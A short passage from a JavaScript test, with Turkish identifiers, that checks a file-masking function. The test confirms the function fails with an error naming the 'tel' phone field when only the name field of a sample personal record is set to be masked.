  const j = path.join(dir, 'v.json'); writeFileSync(j, JSON.stringify([{ ad: 'Ayşe Yılmaz', tel: '0532 111 22 33' }]));
  await assert.rejects(() => I.maskeleDosya(cfg, { dosya: j, alanlar: [{ yol: '[].ad' }] }), /\[\]\.tel/);
});
